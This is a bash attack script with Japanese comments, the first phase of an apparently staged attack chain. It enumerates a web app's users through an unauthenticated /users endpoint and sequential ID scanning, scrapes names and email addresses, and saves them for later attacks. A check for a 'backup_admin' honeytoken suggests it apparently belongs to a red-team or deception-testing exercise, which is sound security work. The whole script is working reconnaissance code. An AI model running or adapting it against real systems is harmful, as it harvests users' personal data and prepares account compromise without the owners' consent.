#!/bin/bash
# フェーズ1: ユーザー列挙
# /users が認証なしで公開されていることを利用してユーザー情報を収集

source "$(dirname "$0")/common.sh"

log "=== ユーザー列挙 ==="

# ユーザー一覧取得（認証なし）
log "ユーザー一覧を取得中..."
USER_LIST=$(curl -s "$BASE_URL/users")
STATUS=$(curl -s -o /dev/null -w "%{http_code}" "$BASE_URL/users")

if [ "$STATUS" = "200" ]; then
    ok "ユーザー一覧が認証なしで取得できた (HTTP $STATUS)"
    # HTMLからメールアドレスを抽出
    EMAILS=$(echo "$USER_LIST" | grep -oP '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}' | sort -u)
    if [ -n "$EMAILS" ]; then
        ok "発見したメールアドレス:"
        echo "$EMAILS"
    fi
else
    warn "ユーザー一覧: HTTP $STATUS"
fi

sleep_delay

# IDを連番で総当たりしてユーザー詳細を取得
log "ユーザーID連番スキャン (1-20)..."
FOUND_USERS=()
for i in $(seq 1 20); do
    STATUS=$(curl -s -o /dev/null -w "%{http_code}" "$BASE_URL/users/$i")
    if [ "$STATUS" = "200" ]; then
        INFO=$(curl -s "$BASE_URL/users/$i")
        NAME=$(echo "$INFO" | grep -oP '<h\d[^>]*>[^<]+</h\d>' | head -1 | sed 's/<[^>]*>//g' | xargs)
        EMAIL=$(echo "$INFO" | grep -oP '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}' | head -1)
        ok "ユーザー発見: id=$i name='$NAME' email='$EMAIL'"
        FOUND_USERS+=("$i:$EMAIL")

        # ハニートークン（backup_admin）を発見した場合
        if echo "$EMAIL" | grep -qi "backup_admin"; then
            warn "!!! ハニートークン発見: backup_admin (id=$i) !!!"
        fi
    fi
    sleep 0.3
done

log "列挙完了: ${#FOUND_USERS[@]} ユーザー発見"
for u in "${FOUND_USERS[@]}"; do
    echo "  $u"
done

# 発見したユーザーをファイルに保存（後続の攻撃で使用）
printf '%s\n' "${FOUND_USERS[@]}" > /tmp/found_users.txt
ok "ユーザー情報を /tmp/found_users.txt に保存"
